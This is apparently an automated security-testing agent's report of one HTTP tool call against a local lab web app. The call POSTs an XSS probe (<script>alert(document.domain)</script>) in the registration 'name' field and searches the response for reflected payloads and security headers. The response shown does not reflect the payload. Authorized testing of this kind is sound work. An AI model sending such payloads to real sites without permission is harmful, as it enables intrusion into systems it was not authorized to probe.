# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-2
- **Identifier**: reg_xss_post_name_script_follo
- **Call ID**: 3ELKiLBhqrExUibmrB5c1fUH6If

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg'
https: auto
keyword: <script>
method: POST
post-params: csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg&name=<script>alert(document.domain)</script>&password=testpass1234
redirect-times: 3
regexp-match: <script>alert\(document\.domain\)</script>|<img src=x onerror=alert\(1\)>|Content-Security-Policy|X-XSS-Protection
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32790/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32790/accounts/register/step1/)
[info] redirect #1 [302] -> /accounts/register/step2/
[info] request packet (299 bytes):
GET /accounts/register/step2/ HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: //127.0.0.1:32790/accounts/register/step1/
Cookie: sessionid=6l676x3uahx1d2xk6yioog5ud1seg7ci


[info] remote 127.0.0.1:32790 is open
[info] dns: 271ns, connect: 489.886µs, server: 11.428707ms, total: 13.408102ms
[info] response: HTTP/1.1 200 OK (body size: 2021)
[info] request packet [size:299] saved to /home/djx/yakit-projects/temp/http-request-2836880245.txt
[info] response packet [size:2454] saved to /home/djx/yakit-projects/temp/http-response-2469224999.txt
[info] 1 redirects recorded, saved to /home/djx/yakit-projects/temp/http-redirect-logs-3912059369.txt
[info] response packet (2454 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 07:15:35 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  csrftoken=SM6DLBgrG93vIzzhVWPoUI8ivOYI6QQM; expires=Thu, 27 May 2027 07:15:35 GMT; Max-Age=31449600; Path=/; SameSite=Lax
Content-Length: 2021

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Register - Step 2</title>
    <!-- Bootstrap CSS -->
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        input {
          width: 100%;
        }
        .gallery {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 20px;
            margin-top: 20px;
        }
        .gallery-item {
            border: 1px solid #ccc;
            padding: 10px;
            text-align: center;
        }
        .gallery-item img {
            max-width: 100%;
            height: auto;
        }
    </style>
    
    
</head>
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 2: Enter your Email</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="UQoUnuz2BCfMW6y1edH2gDtAO7nseRQ2CsknYVFj7B87uvX8ZZmg0brI9Lb0axwE">
                <div class="form-group">
                    <label for="id_email">Email:</label>
                    <input type="email" name="email" maxlength="320" required id="id_email">
                </div>
                <button type="submit" class="btn btn-primary">Next</button>
            </form>
        </div>
    </div>    
</div>


    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>

[info] searching keyword pattern: <script>
[info] searching regexp pattern: <script>alert\(document\.domain\)</script>|<img src=x onerror=alert\(1\)>|Content-Security-Policy|X-XSS-Protection
``````````

## STDERR

(empty)
